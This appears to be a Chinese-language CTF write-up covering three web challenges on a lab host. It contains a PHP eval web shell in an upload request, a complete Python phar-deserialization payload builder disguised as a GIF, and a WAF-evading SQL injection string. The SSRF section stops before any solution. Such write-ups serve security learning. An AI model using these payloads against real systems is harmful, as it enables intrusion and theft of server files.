```
题目方向：Crpto
来源：kali 做题包
```

## 一、web 01-文件检查

1.题目地址：[Web 01 · 文件检查](http://192.168.183.150:9011/)

```
文件检查服务
通过 ?file= 参数检查文件是否存在。

上传的文件保存在 uploads/ 目录。
```

2.考点分析：文件上传，php反序列化。

3.解题过程

a）随便上传个文件，返回：文件过大；

b）burp抓包修改：

```
POST /upload.php HTTP/1.1
Host: 192.168.183.150:9011
Content-Length: 215
Cache-Control: max-age=0
Accept-Language: zh-CN,zh;q=0.9
Upgrade-Insecure-Requests: 1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarydijYQ36C0h4jfTrl
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36
Origin: http://192.168.183.150:9011
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.183.150:9011/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

------WebKitFormBoundarydijYQ36C0h4jfTrl
Content-Disposition: form-data; name="file"; filename="1.png"
Content-Type: image/jpeg

GIF89a
<?php @eval($_POST["pass"]);
------WebKitFormBoundarydijYQ36C0h4jfTrl--

HTTP/1.1 200 OK
Date: Sat, 31 Oct 2026 07:24:55 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: PHP/8.2.34
Content-Length: 59
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8

上传成功：uploads/1d1fb4981a3d8205f1574f38efb063e8.png
```

c）后来发现不对——不能上传`.htacess` 文件。本题不是传统意义上的上传马连接，而是php phar反序列化：

```
import struct, zlib, hashlib

def u32(x):
    return struct.pack('<I', x & 0xffffffff)

# 1. 目标路径 (可先试 /flag，不行再换 /flag.txt 等)
target_path = b"/flag.txt"
# 2. 构造 Inspector 对象的序列化字符串
ser = b'O:9:"Inspector":1:{s:4:"file";s:%d:"%s";}' % (len(target_path), target_path)

# 3. Phar Stub (必需，魔术字)
stub = b'<?php __HALT_COMPILER(); ?>'

# 4. 一个占位文件条目 (Phar 要求至少包含一个文件)
fname = b'a.txt'
data = b'AAAA'
entry = u32(len(fname)) + fname
entry += u32(len(data)) + u32(0) + u32(len(data))
entry += u32(zlib.crc32(data) & 0xffffffff) + u32(0x000001B6) + u32(0)

# 5. 组装 Manifest 清单
body = u32(1)                          # 文件数量 = 1
body += struct.pack('>H', 0x1100)      # API 版本 (大端)
body += u32(0x00010000)                # 标志位：带签名
body += u32(0)                         # 别名长度
body += u32(len(ser)) + ser            # ★ 恶意元数据长度 + 内容
body += entry                          # 追加文件条目

mlen = len(body)
# 防坑：manifest 长度最低字节不能是 \n 或 \r
if (mlen & 0xFF) in (0x0A, 0x0D):
    body += b'\x00'; mlen += 1

# 6. 组装并计算签名 (MD5)
pre = stub + u32(mlen) + body + data
sig = hashlib.md5(pre).digest()
blob = pre + sig + u32(1) + b'GBMB'    # 摘要 + 签名类型(1=MD5) + 魔数

# 7. 保存为 .gif 以绕过上传白名单
open('payload.gif', 'wb').write(blob)
print("[+] payload.gif 生成完毕，大小:", len(blob), "字节")
```

生成payload.gif上传，成功获取到flag:
`flag{ph4r_d3s3r14l1z3}`

d）.反思：不能看到文件上传就想到内存马——可能是只读的反序列化。

## 二、web 02-文件检索

1.题目：[Web 02 · 检索](http://192.168.183.150:9012/)

```
安全加固：拦截 union、--、# 和空白字符。
```

一看就是sql注入。

2.考点分析：SQL注入，waf拦截

3.解题过程

搜索框输入`1`，跳转`/search?q=1` ，页面显示：`不存在`

```
/search?q=1'or'a'%3d'a

HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.11.18
Date: Sat, 31 Oct 2026 07:50:13 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 117

<p>存在</p><hr><h3>Welcome</h3><p>Welcome to the search service.</p><h3>About</h3><p>This is a CTF search demo.</p>
```

但是没见到flag.。

## 二、web 03-网址预览

1.题目：(http://192.168.183.150:9013

2.考点分析：ssrf

3.解题过程